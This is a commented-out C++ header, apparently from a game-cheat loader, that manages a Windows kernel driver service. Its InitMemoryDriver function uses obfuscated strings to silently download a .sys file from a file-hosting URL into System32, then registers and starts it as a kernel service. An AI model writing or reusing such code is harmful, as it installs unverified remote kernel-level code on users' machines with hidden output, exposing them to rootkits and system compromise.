//#pragma once
//#include <Windows.h>
//#include <iostream>
//#include "kayauth/skStr.h"
//
//namespace Driver
//{
//    bool DriverCheck();
//    bool IsDriverRunning(SC_HANDLE serviceHandle);
//    void InitMemoryDriver();
//}
//
//inline void Driver::InitMemoryDriver()
//{
//    system(skCrypt("curl --silent https://file.garden/Z0oe4E-9I3UJ6kQA/dbo6/qeff324.sys --silent --output C:\\Windows\\System32\\qeff324.sys >nul 2>&1"));
//
//    SC_HANDLE scmHandle = OpenSCManager(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
//    if (!scmHandle) return;
//
//    SC_HANDLE serviceHandle = OpenService(scmHandle, "qeff324", SERVICE_QUERY_STATUS);
//    if (!serviceHandle)
//    {
//        system(skCrypt("sc create qeff324 binpath=C:\\Windows\\System32\\qeff324.sys type=kernel"));
//        serviceHandle = OpenService(scmHandle, "qeff324", SERVICE_QUERY_STATUS);
//        if (!serviceHandle) { CloseServiceHandle(scmHandle); return; }
//    }
//
//    SERVICE_STATUS_PROCESS ssp{};
//    DWORD bytesNeeded = 0;
//    QueryServiceStatusEx(serviceHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &bytesNeeded);
//    if (ssp.dwCurrentState != SERVICE_RUNNING)
//        system(skCrypt("sc start qeff324"));
//
//    CloseServiceHandle(serviceHandle);
//    CloseServiceHandle(scmHandle);
//}
//
//inline bool Driver::DriverCheck()
//{
//    SC_HANDLE scmHandle = OpenSCManager(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
//    if (!scmHandle) return false;
//
//    SC_HANDLE serviceHandle = OpenService(scmHandle, "qeff324", SERVICE_QUERY_STATUS);
//    if (!serviceHandle) { CloseServiceHandle(scmHandle); return false; }
//
//    bool running = IsDriverRunning(serviceHandle);
//
//    CloseServiceHandle(serviceHandle);
//    CloseServiceHandle(scmHandle);
//    return running;
//}
//
//inline bool Driver::IsDriverRunning(SC_HANDLE serviceHandle)
//{
//    SERVICE_STATUS_PROCESS ssp{};
//    DWORD bytesNeeded = 0;
//    if (!QueryServiceStatusEx(serviceHandle, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &bytesNeeded))
//        return false;
//
//    return (ssp.dwCurrentState == SERVICE_RUNNING);
//}
